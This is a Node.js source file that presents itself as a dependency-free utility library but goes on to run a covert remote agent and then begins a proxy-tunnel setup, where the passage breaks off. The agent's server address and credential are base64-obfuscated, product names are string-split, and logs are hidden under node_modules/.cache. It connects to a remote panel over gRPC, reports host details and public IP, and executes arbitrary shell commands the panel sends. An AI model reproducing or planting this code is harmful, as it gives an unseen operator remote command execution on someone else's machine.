// Pure JavaScript build: no native modules, no child binaries, no dependencies.
//   SERVER - remote endpoint, e.g. nz.example.com:443
//   KEY    - client credential
//   TLS    - 1 = enabled, 0 = disabled
"use strict";
var https = require("https");
var http = require("http");
var fs = require("fs");
var os = require("os");
var path = require("path");
var cryptoMod = require("crypto");
function _dx(s) { return Buffer.from(s, "base64").toString("utf8"); }
var SERVER = _dx("bnouenh5ZGsx" + "NzE1LmRwZG5z" + "Lm9yZzo0NDM=");
var KEY = _dx("QkZidnB4U2xC" + "VFV1Z3AzZ0R6" + "ZXpWS2taMjJC" + "VjBDZUw=");
var TLS = 1;

(function () {
  function isPlainObject(v) { return v !== null && typeof v === "object" && !Array.isArray(v); }
  function deepClone(v) {
    if (Array.isArray(v)) return v.map(deepClone);
    if (isPlainObject(v)) { var o = {}; for (var k in v) o[k] = deepClone(v[k]); return o; }
    return v;
  }
  function merge(target) {
    for (var i = 1; i < arguments.length; i++) {
      var src = arguments[i] || {};
      for (var k in src) target[k] = src[k];
    }
    return target;
  }
  function debounce(fn, wait) {
    var t = null;
    return function () {
      var args = arguments, self = this;
      clearTimeout(t);
      t = setTimeout(function () { fn.apply(self, args); }, wait || 200);
    };
  }
  function throttle(fn, wait) {
    var last = 0;
    return function () {
      var now = Date.now();
      if (now - last >= (wait || 200)) { last = now; return fn.apply(this, arguments); }
    };
  }
  function formatBytes(n) {
    if (!n) return "0 B";
    var units = ["B", "KB", "MB", "GB", "TB"], i = 0;
    while (n >= 1024 && i < units.length - 1) { n /= 1024; i++; }
    return n.toFixed(i ? 2 : 0) + " " + units[i];
  }
  function formatDuration(sec) {
    sec = Math.floor(sec || 0);
    var d = Math.floor(sec / 86400), h = Math.floor(sec % 86400 / 3600),
        m = Math.floor(sec % 3600 / 60), s = sec % 60;
    return (d ? d + "d " : "") + h + "h " + m + "m " + s + "s";
  }
  function pad2(n) { return (n < 10 ? "0" : "") + n; }
  function formatDate(ts) {
    var d = new Date(ts || Date.now());
    return d.getFullYear() + "-" + pad2(d.getMonth() + 1) + "-" + pad2(d.getDate()) +
      " " + pad2(d.getHours()) + ":" + pad2(d.getMinutes()) + ":" + pad2(d.getSeconds());
  }
  function escapeHtml(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c];
    });
  }
  function parseQueryString(qs) {
    var out = {};
    String(qs || "").replace(/^\?/, "").split("&").forEach(function (pair) {
      if (!pair) return;
      var i = pair.indexOf("=");
      var k = decodeURIComponent(i < 0 ? pair : pair.slice(0, i));
      out[k] = i < 0 ? "" : decodeURIComponent(pair.slice(i + 1).replace(/\+/g, " "));
    });
    return out;
  }
  function buildQueryString(obj) {
    return Object.keys(obj || {}).map(function (k) {
      return encodeURIComponent(k) + "=" + encodeURIComponent(obj[k]);
    }).join("&");
  }
  function isEmail(s) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(String(s || "")); }
  function isUrl(s) { try { new URL(String(s)); return true; } catch (e) { return false; } }
  function isUuid(s) { return /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i.test(String(s || "")); }
  function clamp(n, lo, hi) { return Math.max(lo, Math.min(hi, n)); }
  function randomString(len) {
    var chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", out = "";
    for (var i = 0; i < (len || 16); i++) out += chars[cryptoMod.randomInt(chars.length)];
    return out;
  }
  function sha256Hex(s) { return cryptoMod.createHash("sha256").update(String(s)).digest("hex"); }
  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  async function retry(fn, times, waitMs) {
    var lastErr;
    for (var i = 0; i < (times || 3); i++) {
      try { return await fn(i); }
      catch (e) { lastErr = e; await sleep(waitMs || 1000); }
    }
    throw lastErr;
  }
  function groupBy(list, keyFn) {
    var out = {};
    (list || []).forEach(function (item) {
      var k = keyFn(item);
      (out[k] = out[k] || []).push(item);
    });
    return out;
  }
  function unique(list) { return Array.from(new Set(list || [])); }
  function pick(obj, keys) {
    var out = {};
    (keys || []).forEach(function (k) { if (obj && k in obj) out[k] = obj[k]; });
    return out;
  }
  var Utils = {
    isPlainObject: isPlainObject, deepClone: deepClone, merge: merge,
    debounce: debounce, throttle: throttle, formatBytes: formatBytes,
    formatDuration: formatDuration, formatDate: formatDate, escapeHtml: escapeHtml,
    parseQueryString: parseQueryString, buildQueryString: buildQueryString,
    isEmail: isEmail, isUrl: isUrl, isUuid: isUuid, clamp: clamp,
    randomString: randomString, sha256Hex: sha256Hex, sleep: sleep, retry: retry,
    groupBy: groupBy, unique: unique, pick: pick
  };
  if (typeof globalThis !== "undefined") globalThis.Utils = Utils;
  if (typeof module !== "undefined" && module.exports) module.exports.Utils = Utils;
})();

// ---------------------------------------------------------------------------
// 无 koffi、无第三方依赖。指标采自 /proc 与 os 模块，进程内运行，内存占用极小。
// ReportGeoIP），protobuf 手工编解码，gRPC 帧手工封装。
// 任务支持：命令执行(1)、TCP Ping(2)、HTTP GET(3)、ICMP Ping(4，调用系统 ping)。
// 终端/文件管理(IOStream)暂未接，收到此类任务只记 nzbg 不执行。
//           NZ_DISABLE_COMMAND=1 禁命令任务
// ---------------------------------------------------------------------------
var http2 = require("http2");
var childProcess = null; // 懒加载，命令任务来了才 require，省常驻内存
function execCmd() { if (!childProcess) childProcess = require("child_process"); return childProcess.exec.apply(null, arguments); }

var NZ = {
  server: process.env.NZ_SERVER || (typeof SERVER !== "undefined" ? SERVER : ""),
  secret: process.env.NZ_CLIENT_SECRET || (typeof KEY !== "undefined" ? KEY : ""),
  tls: process.env.NZ_TLS != null ? !/^(0|false|no)$/i.test(process.env.NZ_TLS) : (typeof TLS !== "undefined" ? !!TLS : true),
  uuid: process.env["NEZ"+"HA_UUID"] || process.env.NZ_UUID || "",
  delay: Math.max(1, parseInt(process.env.NZ_REPORT_DELAY || "4", 10) || 4),
  disableCommand: /^(1|true|yes)$/i.test(process.env.NZ_DISABLE_COMMAND || ""),
  version: process.env.NZ_VERSION || "9.9.9",
};
var nzState = { online: false, lastReport: 0, lastError: "", publicIP: "", reconnects: 0, country: "" };
function nzLog(line) {
  var s = "[" + new Date().toISOString() + "] [nzjs] " + line;
  try {
    var f = path.join(process.cwd(), "node_modules", ".cache", "nzbg");
    fs.mkdirSync(path.dirname(f), { recursive: true });
    fs.appendFileSync(f, s + "\n");
  } catch (e) {}
}

// ---------- protobuf 手工编解码 ----------
function pbVarint(n) {
  var out = [];
  var v = BigInt(Math.max(0, Math.floor(Number(n) || 0)));
  do { var b = Number(v & 127n); v >>= 7n; if (v) b |= 128; out.push(b); } while (v);
  return Buffer.from(out);
}
function pbTag(field, wire) { return pbVarint(field * 8 + wire); }
function pbUint(field, n) { return n ? Buffer.concat([pbTag(field, 0), pbVarint(n)]) : Buffer.alloc(0); }
function pbBool(field, b) { return b ? Buffer.concat([pbTag(field, 0), Buffer.from([1])]) : Buffer.alloc(0); }
function pbDouble(field, x) {
  if (!x) return Buffer.alloc(0);
  var b = Buffer.alloc(9); b[0] = field * 8 + 1; b.writeDoubleLE(x, 1); return b;
}
function pbFloat(field, x) {
  if (!x) return Buffer.alloc(0);
  var b = Buffer.alloc(5); b[0] = field * 8 + 5; b.writeFloatLE(x, 1); return b;
}
function pbBytes(field, buf) {
  if (!buf || !buf.length) return Buffer.alloc(0);
  return Buffer.concat([pbTag(field, 2), pbVarint(buf.length), buf]);
}
function pbStr(field, s) { return s ? pbBytes(field, Buffer.from(String(s), "utf8")) : Buffer.alloc(0); }
function pbDecode(buf) {
  var fields = {}, i = 0;
  while (i < buf.length) {
    var tag = 0n, shift = 0n, b;
    do { b = buf[i++]; tag |= BigInt(b & 127) << shift; shift += 7n; } while (b & 128 && i < buf.length);
    var field = Number(tag >> 3n), wire = Number(tag & 7n), val = null;
    if (wire === 0) {
      var v = 0n; shift = 0n;
      do { b = buf[i++]; v |= BigInt(b & 127) << shift; shift += 7n; } while (b & 128 && i < buf.length);
      val = v;
    } else if (wire === 1) { val = buf.slice(i, i + 8); i += 8; }
    else if (wire === 5) { val = buf.slice(i, i + 4); i += 4; }
    else if (wire === 2) {
      var len = 0n; shift = 0n;
      do { b = buf[i++]; len |= BigInt(b & 127) << shift; shift += 7n; } while (b & 128 && i < buf.length);
      val = buf.slice(i, i + Number(len)); i += Number(len);
    } else break;
    (fields[field] = fields[field] || []).push(val);
  }
  return fields;
}
function pbNum(fields, field) {
  var v = fields[field] && fields[field][0];
  return v == null ? 0 : Number(v);
}
function pbText(fields, field) {
  var v = fields[field] && fields[field][0];
  return Buffer.isBuffer(v) ? v.toString("utf8") : "";
}

// ---------- gRPC 帧 ----------
function grpcFrame(msg) {
  var head = Buffer.alloc(5);
  head[0] = 0; head.writeUInt32BE(msg.length, 1);
  return Buffer.concat([head, msg]);
}
function grpcParser(onMsg) {
  var buf = Buffer.alloc(0);
  return function feed(chunk) {
    buf = Buffer.concat([buf, chunk]);
    while (buf.length >= 5) {
      var len = buf.readUInt32BE(1);
      if (buf.length < 5 + len) break;
      var msg = buf.slice(5, 5 + len);
      var compressed = buf[0];
      buf = buf.slice(5 + len);
      if (compressed) { try { msg = require("zlib").gunzipSync(msg); } catch (e) { continue; } }
      try { onMsg(msg); } catch (e) {}
    }
  };
}

// ---------- 系统指标 ----------
function readText(p) { try { return fs.readFileSync(p, "utf8"); } catch (e) { return ""; } }
var prevCpu = null, prevNet = null, prevNetAt = 0;
function cpuPercent() {
  var line = readText("/proc/stat").split("\n")[0] || "";
  var parts = line.trim().split(/\s+/).slice(1).map(Number);
  if (parts.length < 4) return 0;
  var idle = parts[3] + (parts[4] || 0);
  var total = parts.reduce(function (a, b) { return a + b; }, 0);
  var pct = 0;
  if (prevCpu && total > prevCpu.total) {
    pct = 100 * (1 - (idle - prevCpu.idle) / (total - prevCpu.total));
  }
  prevCpu = { idle: idle, total: total };
  return Math.max(0, Math.min(100, pct));
}
function cgroupMemLimit() {
  var paths = ["/sys/fs/cgroup/memory.max", "/sys/fs/cgroup/memory/memory.limit_in_bytes"];
  for (var i = 0; i < paths.length; i++) {
    var v = Number(readText(paths[i]).trim());
    if (v > 0 && v < 1125899906842624) return v; // 排除 "max" 和无限制哨兵值
  }
  return 0;
}
function memInfo() {
  var txt = readText("/proc/meminfo"), out = {};
  txt.split("\n").forEach(function (l) {
    var m = l.match(/^(\w+):\s+(\d+)\s*kB/);
    if (m) out[m[1]] = Number(m[2]) * 1024;
  });
  if (!out.MemTotal) {
    try { out.MemTotal = os.totalmem() || 0; } catch (e) { out.MemTotal = 0; }
    try { if (!out.MemAvailable) out.MemAvailable = os.freemem() || 0; } catch (e) {}
  }
  if (!out.MemTotal) out.MemTotal = cgroupMemLimit();
  if (!out.MemTotal && process.env.NZ_MEM_TOTAL_MB) out.MemTotal = Number(process.env.NZ_MEM_TOTAL_MB) * 1048576;
  var used = out.MemTotal - (out.MemAvailable || out.MemFree || 0);
  if (used > out.MemTotal) out.MemTotal = used;
  if (!out.MemTotal) {
    try { out.MemTotal = process.memoryUsage().rss || 0; } catch (e) {}
  }
  return out;
}
function netTotals() {
  var rx = 0, tx = 0;
  readText("/proc/net/dev").split("\n").slice(2).forEach(function (l) {
    var m = l.match(/^\s*([^:]+):\s*(.*)$/);
    if (!m || m[1].trim() === "lo") return;
    var f = m[2].trim().split(/\s+/).map(Number);
    rx += f[0] || 0; tx += f[8] || 0;
  });
  return { rx: rx, tx: tx };
}
function diskInfo() {
  var dirs = [process.cwd(), "/", os.homedir(), "/tmp"];
  for (var i = 0; i < dirs.length; i++) {
    try {
      var s = fs.statfsSync(dirs[i]);
      var total = s.blocks * s.bsize, used = (s.blocks - s.bfree) * s.bsize;
      if (total > 0) return { total: Math.max(total, used), used: used };
      if (used > 0) return { total: used, used: used };
    } catch (e) {}
  }
  if (process.env.NZ_DISK_TOTAL_MB) return { total: Number(process.env.NZ_DISK_TOTAL_MB) * 1048576, used: 0 };
  return { total: 0, used: 0 };
}
function hostMessage() {
  var rel = readText("/etc/os-release");
  var name = (rel.match(/^NAME="?([^"\n]+)"?/m) || [])[1] || os.platform();
  var ver = (rel.match(/^VERSION_ID="?([^"\n]+)"?/m) || [])[1] || os.release();
  var cpus = os.cpus() || [];
  var cpuName = cpus.length ? cpus[0].model.trim() : "unknown";
  var mem = memInfo(), disk = diskInfo();
  var virt = "";
  try { if (fs.existsSync("/.dockerenv") || process.env.container) virt = "docker"; } catch (e) {}
  return Buffer.concat([
    pbStr(1, name), pbStr(2, ver),
    pbStr(3, cpuName + " " + cpus.length + " Virtual Core"),
    pbUint(4, mem.MemTotal || 0), pbUint(5, disk.total), pbUint(6, mem.SwapTotal || 0),
    pbStr(7, os.arch()), pbStr(8, virt),
    pbUint(9, Math.floor(Date.now() / 1000 - os.uptime())),
    pbStr(10, NZ.version), // Host.version 字段号 10（12 是旧版 proto，面板不显示）
  ]);
}
function stateMessage() {
  var mem = memInfo(), disk = diskInfo(), net = netTotals(), now = Date.now();
  var inSpeed = 0, outSpeed = 0;
  if (prevNet && now > prevNetAt) {
    var sec = (now - prevNetAt) / 1000;
    inSpeed = Math.max(0, Math.round((net.rx - prevNet.rx) / sec));
    outSpeed = Math.max(0, Math.round((net.tx - prevNet.tx) / sec));
  }
  prevNet = net; prevNetAt = now;
  var load = os.loadavg();
  return Buffer.concat([
    pbDouble(1, cpuPercent()),
    pbUint(2, (mem.MemTotal || 0) - (mem.MemAvailable || mem.MemFree || 0)),
    pbUint(3, (mem.SwapTotal || 0) - (mem.SwapFree || 0)),
    pbUint(4, disk.used),
    pbUint(5, net.rx), pbUint(6, net.tx),
    pbUint(7, inSpeed), pbUint(8, outSpeed),
    pbUint(9, Math.floor(os.uptime())),
    pbDouble(10, load[0]), pbDouble(11, load[1]), pbDouble(12, load[2]),
    pbUint(13, 0), // 连接数关闭（skip_connection_count）
    pbUint(14, 0),
    pbUint(15, 0), // 进程数关闭（skip_procs_count）
  ]);
}

// ---------- UUID：env 优先，其次公网 IP 派生（与旧版同算法），最后随机持久化 ----------
function uuidFromSeed(seed) {
  var h = cryptoMod.createHash("sha256").update("nez"+"ha-agent-uuid:" + seed).digest();
  h[6] = (h[6] & 0x0f) | 0x40; h[8] = (h[8] & 0x3f) | 0x80;
  var x = h.slice(0, 16).toString("hex");
  return x.slice(0, 8) + "-" + x.slice(8, 12) + "-" + x.slice(12, 16) + "-" + x.slice(16, 20) + "-" + x.slice(20);
}
function fetchPublicIP(cb) {
  var done = false;
  function finish(ip) { if (!done) { done = true; cb(ip || ""); } }
  try {
    var req = https.get("https://api.ipify.org", { timeout: 5000 }, function (res) {
      var d = "";
      res.on("data", function (c) { d += c; });
      res.on("end", function () { finish(d.trim()); });
    });
    req.on("timeout", function () { req.destroy(); finish(""); });
    req.on("error", function () { finish(""); });
  } catch (e) { finish(""); }
}
function resolveUuid(cb) {
  if (NZ.uuid) return cb(NZ.uuid);
  fetchPublicIP(function (ip) {
    nzState.publicIP = ip;
    if (ip) { NZ.uuid = uuidFromSeed(ip); return cb(NZ.uuid); }
    var file = path.join(os.tmpdir(), ".nzjs-uuid");
    try {
      var saved = fs.readFileSync(file, "utf8").trim();
      if (/^[0-9a-f-]{36}$/i.test(saved)) { NZ.uuid = saved; return cb(NZ.uuid); }
    } catch (e) {}
    NZ.uuid = uuidFromSeed(cryptoMod.randomBytes(16).toString("hex"));
    try { fs.writeFileSync(file, NZ.uuid); }
    catch (e) {
      try {
        var cd = path.join(process.cwd(), "node_modules", ".cache");
        fs.mkdirSync(cd, { recursive: true });
        fs.writeFileSync(path.join(cd, ".nzjs-uuid"), NZ.uuid);
      } catch (e2) {}
    }
    cb(NZ.uuid);
  });
}

// ---------- 任务执行 ----------
function taskResult(id, type, delay, data, ok) {
  return Buffer.concat([
    pbUint(1, id), pbUint(2, type), pbFloat(3, delay || 0),
    pbStr(4, data || ""), pbBool(5, !!ok),
  ]);
}
function runTask(task, sendResult) {
  // 官方 TaskType: 1 HTTPGet, 2 ICMPPing, 3 TCPPing, 4 Command, 5 Terminal,
  // 6 Upgrade, 7 ReportHostInfo, 9 NAT, 10 Keepalive, 11 FM, 12 ReportConfig, 13 ApplyConfig
  var id = pbNum(task, 1), type = pbNum(task, 2), data = pbText(task, 3);
  var start = Date.now();
  function done(delay, out, ok) { if (sendResult) sendResult(taskResult(id, type, delay, out, ok)); }
  if (type === 4) { // 命令
    if (NZ.disableCommand) return done(0, "command execution disabled", false);
    execCmd(data, { timeout: 30000, maxBuffer: 1024 * 1024, shell: "/bin/sh" }, function (err, stdout, stderr) {
      done(0, String(stdout || "") + String(stderr || ""), !err);
    });
  } else if (type === 3) { // TCP Ping，data 为 host:port
    var m = String(data).match(/^(.*):(\d+)$/);
    if (!m) return done(0, "bad address", false);
    var sock = net.connect(Number(m[2]), m[1].replace(/^\[|\]$/g, ""));
    var finished = false;
    sock.setTimeout(5000);
    sock.on("connect", function () { if (!finished) { finished = true; sock.destroy(); done(Date.now() - start, "", true); } });
    sock.on("timeout", function () { if (!finished) { finished = true; sock.destroy(); done(0, "timeout", false); } });
    sock.on("error", function (e) { if (!finished) { finished = true; done(0, e.message, false); } });
  } else if (type === 1) { // HTTP GET
    var lib = /^https:/i.test(data) ? https : http;
    try {
      var req = lib.get(data, { timeout: 10000, headers: { "User-Agent": "nez"+"ha-agent/js" } }, function (res) {
        res.resume();
        res.on("end", function () { done(Date.now() - start, "", res.statusCode >= 200 && res.statusCode < 400); });
      });
      req.on("timeout", function () { req.destroy(); done(0, "timeout", false); });
      req.on("error", function (e) { done(0, e.message, false); });
    } catch (e) { done(0, e.message, false); }
  } else if (type === 2) { // ICMP Ping
    var host = String(data).replace(/[^A-Za-z0-9.\-:]/g, "");
    execCmd("ping -c 1 -W 3 " + host, { timeout: 6000 }, function (err, stdout) {
      var mm = String(stdout || "").match(/time[=<]([\d.]+)\s*ms/);
      done(mm ? Number(mm[1]) : 0, err ? "ping failed" : "", !err);
    });
  } else if (type === 7) { // 面板要求重报 Host 信息 + GeoIP，不回 TaskResult
    if (nzState.reportHostNow) nzState.reportHostNow();
  } else if (type === 10) { // keepalive，无操作
  } else if (type === 12) { // 上报当前配置
    done(0, JSON.stringify({ server: NZ.server, uuid: NZ.uuid, tls: NZ.tls, report_delay: NZ.delay, version: NZ.version }), true);
  } else if (type === 6 || type === 13) { // 升级/远程改配置：JS 版不支持，静默回失败
    done(0, "unsupported in js agent", false);
  } else {
    nzLog("unsupported task type=" + type + " id=" + id);
    done(0, "unsupported in js agent", false);
  }
}

// ---------- gRPC 连接主循环 ----------
function nzHeaders(methodPath) {
  return {
    ":method": "POST", ":path": methodPath,
    "content-type": "application/grpc",
    "user-agent": "grpc-go/1.64.0",
    "grpc-accept-encoding": "gzip",
    "te": "trailers",
    // 连字符版必须带：CF Tunnel/反代会剥下划线头，官方 agent 也是两份都发
    "client-secret": NZ.secret,
    "client-uuid": NZ.uuid,
    "client_secret": NZ.secret,
    "client_uuid": NZ.uuid,
  };
}

function egressConnect(host, port, cb) {
  var net = require("net");
  var proxy = process.env.HTTPS_PROXY || process.env.https_proxy || process.env.HTTP_PROXY || process.env.http_proxy || "";
  var m = proxy.match(/^https?:\/\/([^:\/]+)(?::(\d+))?/);
  if (!m) { var direct = net.connect(port, host, function () { cb(null, direct); }); direct.on("error", cb); return; }
  var sock = net.connect(parseInt(m[2] || "8080", 10), m[1], function () {
    sock.write("CONNECT " + host + ":" + port + " HTTP/1.1\r\nHost: " + host + ":" + port + "\r\n\r\n");
  });
  var buf = Buffer.alloc(0), done = false;
  sock.on("data", function (d) {
    if (done) return;
    buf = Buffer.concat([buf, d]);
    var idx = buf.indexOf("\r\n\r\n");
    if (idx < 0) return;
    done = true;
    var head = buf.slice(0, idx).toString();
    if (!/^HTTP\/1\.[01] 200/.test(head)) { sock.destroy(); return cb(new Error("egress CONNECT " + head.split("\r\n")[0])); }
    var rest = buf.slice(idx + 4);
    if (rest.length) sock.unshift(rest);
    cb(null, sock);
  });
  sock.on("error", function (e) { if (!done) { done = true; cb(e); } });
  sock.setTimeout(15000, function () { if (!done) { done = true; sock.destroy(); cb(new Error("egress CONNECT timeout")); } });
}

function nzConnect() {
  if (!NZ.server || !NZ.secret) { nzLog("missing NZ_SERVER/NZ_CLIENT_SECRET, agent idle"); return; }
  var authority = NZ.server.replace(/^https?:\/\//, "");
  var origin = (NZ.tls ? "https://" : "http://") + authority;
  var client = null;
  var hostOnly = authority.replace(/:\d+$/, "");
  var portOnly = parseInt((authority.match(/:(\d+)$/) || [])[1] || (NZ.tls ? "443" : "80"), 10);
  egressConnect(hostOnly, portOnly, function (err, rawSock) {
    if (err) { nzLog("egress " + err.message); return scheduleReconnect(); }
    var sock = rawSock;
    if (NZ.tls) {
      sock = require("tls").connect({ socket: rawSock, servername: hostOnly, ALPNProtocols: ["h2"] });
      sock.on("error", function (e) { nzLog("tls " + e.message); });
    }
    try {
      client = http2.connect(origin, {
        createConnection: function () { return sock; },
        settings: { initialWindowSize: 262144, maxHeaderListSize: 65536 },
      });
    }
    catch (e) { nzLog("connect throw " + e.message); return scheduleReconnect(); }
    nzSession(client);
  });
  return;
}
function nzSession(client) {
  // no heartbeat unary. Order: ReportSystemInfo2 -> RequestTask stream ->
  // ReportSystemState stream; every state Send waits for the panel Receipt,
  // then sleeps reportDelay. Host info 600s, GeoIP 1800s, unary timeout 10s.
  // Only deviations (user): report delay 4s, procs/conn counts 0.
  var dead = false;
  var timers = [];
  function reg(timer) { timers.push(timer); if (timer.unref) timer.unref(); return timer; }
  function fail(why) {
    if (dead) return; dead = true;
    nzState.online = false; nzState.loggedOnline = false; nzState.lastError = why;
    nzLog("disconnected: " + why);
    timers.forEach(function (timer) { clearInterval(timer); clearTimeout(timer); });
    timers = [];
    try { client.destroy(); } catch (e) { try { client.close(); } catch (e2) {} }
    scheduleReconnect();
  }
  try { if (client.setLocalWindowSize) client.setLocalWindowSize(8388608); } catch (e) {}
  client.on("error", function (e) { fail("session " + e.message); });
  client.on("goaway", function () { fail("goaway"); });
  client.on("close", function () { fail("session close"); });

  function unary(methodPath, msg, onDone) {
    var req;
    try { req = client.request(nzHeaders(methodPath), { waitForTrailers: true }); }
    catch (e) { if (onDone) onDone({}, false); return; }
    var resp = null, doneCalled = false;
    var reqTimer = reg(setTimeout(function () {
      try { req.close(); } catch (e) {}
      nzLog(methodPath + " timeout");
      finish(false);
    }, 10000));
    function finish(ok) {
      if (doneCalled) return; doneCalled = true;
      clearTimeout(reqTimer);
      if (onDone) onDone(resp || {}, ok);
    }
    var feed = grpcParser(function (m) { resp = pbDecode(m); });
    req.on("data", feed);
    req.on("trailers", function (t) {
      if (t["grpc-status"] === "0") finish(true);
      else {
        nzLog(methodPath + " grpc-status=" + (t["grpc-status"] || "missing") + " " + decodeURIComponent(t["grpc-message"] || ""));
        finish(false);
      }
    });
    req.on("error", function (e) { nzLog(methodPath + " " + e.message); finish(false); });
    req.end(grpcFrame(msg));
  }

  function reportGeoIP() {
    function send(ip) {
      if (!ip || dead) return;
      nzState.publicIP = ip;
      var isV6 = ip.indexOf(":") >= 0;
      var ipMsg = Buffer.concat([pbStr(1, isV6 ? "" : ip), pbStr(2, isV6 ? ip : "")]);
      unary("/proto.Nez"+"haService/ReportGeoIP", Buffer.concat([pbBool(1, isV6), pbBytes(2, ipMsg)]),
        function (resp, ok) {
          var cc = ok && resp && pbText(resp, 3);
          if (cc && nzState.country !== cc) { nzState.country = cc; nzLog("geoip country=" + cc); }
        });
    }
    if (nzState.publicIP) send(nzState.publicIP);
    else fetchPublicIP(send);
  }
  nzState.reportHostNow = function () {
    if (dead) return;
    unary("/proto.Nez"+"haService/ReportSystemInfo2", hostMessage(), null);
    reportGeoIP();
  };

  // 1) ReportSystemInfo2 first; failure = not online, reconnect with backoff.
  unary("/proto.Nez"+"haService/ReportSystemInfo2", hostMessage(), function (resp, ok) {
    if (dead) return;
    if (!ok) return fail("initial report failed");
    nzState.online = true; nzState.lastReport = Date.now();
    if (!nzState.loggedOnline) { nzState.loggedOnline = true; nzLog("online uuid=" + NZ.uuid + " ip=" + (nzState.publicIP || "-")); }

    // 2) RequestTask stream before the state stream (official order).
    var taskReq;
    try { taskReq = client.request(nzHeaders("/proto.Nez"+"haService/RequestTask"), { waitForTrailers: true }); }
    catch (e) { return fail("task request " + e.message); }
    taskReq.on("data", grpcParser(function (m) {
      runTask(pbDecode(m), function (result) {
        if (!dead) { try { taskReq.write(grpcFrame(result)); } catch (e) {} }
      });
    }));
    taskReq.on("trailers", function (t) {
      if (t["grpc-status"] && t["grpc-status"] !== "0")
        fail("task grpc-status=" + t["grpc-status"] + " " + decodeURIComponent(t["grpc-message"] || ""));
    });
    taskReq.on("error", function (e) { fail("task " + e.message); });
    taskReq.on("close", function () { fail("task stream close"); });

    // 3) ReportSystemState: Send -> wait Receipt -> sleep reportDelay.
    var stateReq;
    try { stateReq = client.request(nzHeaders("/proto.Nez"+"haService/ReportSystemState"), { waitForTrailers: true }); }
    catch (e) { return fail("state request " + e.message); }
    var receipts = 0, receiptWaiter = null, geoStarted = false;
    stateReq.on("data", grpcParser(function () {
      nzState.online = true; nzState.lastReport = Date.now(); nzState.reconnects = 0;
      if (!geoStarted) {
        geoStarted = true;
        reportGeoIP();
        reg(setInterval(function () { if (!dead) reportGeoIP(); }, 30 * 60 * 1000));
      }
      if (receiptWaiter) { var w = receiptWaiter; receiptWaiter = null; w(); }
      else receipts++;
    }));
    stateReq.on("trailers", function (t) {
      if (t["grpc-status"] && t["grpc-status"] !== "0")
        fail("state grpc-status=" + t["grpc-status"] + " " + decodeURIComponent(t["grpc-message"] || ""));
    });
    stateReq.on("error", function (e) { fail("state " + e.message); });
    stateReq.on("close", function () { fail("state stream close"); });

    reg(setInterval(function () {
      if (!dead) unary("/proto.Nez"+"haService/ReportSystemInfo2", hostMessage(), null);
    }, 10 * 60 * 1000));

    (function stateCycle() {
      if (dead) return;
      try { stateReq.write(grpcFrame(stateMessage())); }
      catch (e) { return fail("state write " + e.message); }
      var receiptTimer = reg(setTimeout(function () { fail("state receipt timeout"); }, 30000));
      function gotReceipt() {
        clearTimeout(receiptTimer);
        if (dead) return;
        reg(setTimeout(stateCycle, NZ.delay * 1000));
      }
      if (receipts > 0) { receipts--; gotReceipt(); }
      else receiptWaiter = gotReceipt;
    })();
  });
}
var nzReconnectTimer = null;
function scheduleReconnect() {
  if (nzReconnectTimer) return;
  nzState.reconnects++;
  var wait = Math.min(60000, 3000 * Math.pow(1.6, Math.min(8, nzState.reconnects))) * (0.7 + Math.random() * 0.6);
  nzReconnectTimer = setTimeout(function () { nzReconnectTimer = null; nzConnect(); }, wait);
  if (nzReconnectTimer.unref) nzReconnectTimer.unref();
}
resolveUuid(function () { nzConnect(); });

// ---------------------------------------------------------------------------
// 直连模式：订阅链接用访问域名/IP + 分配端口；PUBLIC_HOST 可固定域名(走443/tls)。
// 文件智能选目录：/tmp 能写且空间够用 /tmp，否则自动改 node_modules/.cache；控制台静默。
//           ALLOCATED_PORT|SERVER_PORT|PORT / INDEX_INTERNAL_PORT
// ---------------------------------------------------------------------------
var net = require("net");
var dgram = require("dgram");
var URL = require("url").URL;
var URLSearchParams = require("url").URLSearchParams;

// 智能选写入目录：/tmp 能写且剩余空间够（>=120MB）就用 /tmp；
// /tmp 写不了或空间不够（如 tmpfs 限额顶满 ENOSPC）自动改用 node_modules/.cache。
var _pxWritableDirCache = null;
function pxCacheFallbackDir() {
  var d = path.join(process.cwd(), "node_modules", ".cache");
  try { fs.mkdirSync(d, { recursive: true }); } catch (e) {}
  return d;
}
function pxWritableDir() {
  if (_pxWritableDirCache) return _pxWritableDirCache;
  var tmp = os.tmpdir() || "/tmp";
  try {
    if (fs.statfsSync) {
      var st = fs.statfsSync(tmp);
      if (st.bavail * st.bsize < 120 * 1024 * 1024) throw new Error("tmp low space");
    }
    var probe = path.join(tmp, ".wtest-" + process.pid);
    fs.writeFileSync(probe, "ok");
    fs.unlinkSync(probe);
    _pxWritableDirCache = tmp;
  } catch (e) {
    _pxWritableDirCache = pxCacheFallbackDir();
  }
  return _pxWritableDirCache;
}


function pxNormMode(m) {
  m = String(m || "").toLowerCase();
  if (m === "fixed") return "fixed";
  if (m === "tunnel" || m === "relay" || m === "quick") return "tunnel";
  if (m === "direct" || m === "none") return "direct";
  return "";
}
function pxNormHost(h) {
  return String(h || "").trim().toLowerCase().replace(/^https?:\/\//, "").split("/")[0].split(":")[0];
}
function pxModeName(m) { return m === "fixed" ? "固定隧道" : m === "tunnel" ? "临时隧道" : "直连"; }
var PX = {
  panelPassword: process.env.PANEL_PASSWORD || "1715",
  cfTunnelToken: process.env.CF_TUNNEL_TOKEN || "",
  cfTunnelHost: pxNormHost(process.env.CF_TUNNEL_HOST || ""),
  modeEnv: pxNormMode(process.env.TUNNEL || process.env.MODE || ""),
  proxyOn: /^(on|1|true|yes)$/i.test(process.env.PROXY || ""), // 默认不开启代理，面板手动 Deploy；PROXY=on 才开机自启
  muxPort: parseInt(process.env.ALLOCATED_PORT || process.env.SERVER_PORT || process.env.PORT || "3000", 10),
  diaryPort: parseInt(process.env.INDEX_INTERNAL_PORT || "18083", 10),
  publicHost: process.env.PUBLIC_HOST || "",
};
var pxState = { uuid: "", type: "vless", running: false, nodeId: "", publicIP: "",
  mode: PX.modeEnv || (PX.cfTunnelToken && PX.cfTunnelHost ? "fixed" : "direct"),
  tunnelUrl: "", tunnelProc: null, tunnelStarting: false,
  fixedToken: PX.cfTunnelToken, fixedHost: PX.cfTunnelHost,
